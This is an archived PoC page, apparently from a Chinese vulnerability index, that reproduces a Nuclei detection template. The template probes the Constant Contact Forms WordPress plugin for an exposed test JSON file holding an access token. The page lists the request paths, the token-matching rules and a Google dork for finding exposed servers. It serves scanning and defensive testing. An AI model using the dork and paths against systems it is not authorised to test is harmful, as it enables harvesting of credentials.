---
title: 'get-access-token-json: Get Access Token Json'
cve: ''
severity: 低危
type: ''
vendor: constantcontact
product: get access token json
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/get-access-token-json.yaml
biupoc_url: https://poc.biu.life/ti/o7zuros9FxYT5p5jlio8ht-0tiw6rUhU9m-MHNGG0LDOQKYUKNlqEbW33f36Kti-xUAJFGndmORzfaEtYQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/exposures/files/get-access-token-json.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.1.1
- https://github.com/projectdiscovery/nuclei-templates/commits?after=c8ca6db8f85ac16e025a7956fae45bb683f46afa+34
---

# get-access-token-json: Get Access Token Json

> 数据来源：[BiuPoC](https://poc.biu.life/ti/o7zuros9FxYT5p5jlio8ht-0tiw6rUhU9m-MHNGG0LDOQKYUKNlqEbW33f36Kti-xUAJFGndmORzfaEtYQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：get access token json
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Internal file is exposed in Constant Contact Forms wordpress plugin.

## PoC

```yaml
id: get-access-token-json

info:
  name: Get Access Token Json
  author: DhiyaneshDK
  severity: low
  description: Internal file is exposed in Constant Contact Forms wordpress plugin.
  classification:
    cpe: cpe:2.3:a:constantcontact:constant_contact_forms:*:*:*:*:wordpress:*:*:*
  metadata:
    verified: true
    max-request: 2
    vendor: constantcontact
    product: constant_contact_forms
    google-query: intitle:"index of" "get_access_token.json"
  tags: exposure,files,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/constant-contact-forms/vendor/constantcontact/constantcontact/test/Json/Auth/get_access_token.json"
      - "{{BaseURL}}/wp-content/plugins/constant-contact-api-old/vendor/constantcontact/constantcontact/test/Json/Auth/get_access_token.json"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"access_token":'
          - '"token_type":'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a004730450221008e96cc213e60ea33ca1e1da67a4f4115e00da60f99b8d88ad4c802a25a229feb022049b9e6f350b77a6f9953303d20abfe9677df4b4bd9f903523c232fd25248e2dd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_get-access-token-json-get-access-token-json.yaml`](../../pocs/2025/2025_get-access-token-json-get-access-token-json.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/get-access-token-json.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/exposures/files/get-access-token-json.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.1.1
- https://github.com/projectdiscovery/nuclei-templates/commits?after=c8ca6db8f85ac16e025a7956fae45bb683f46afa+34
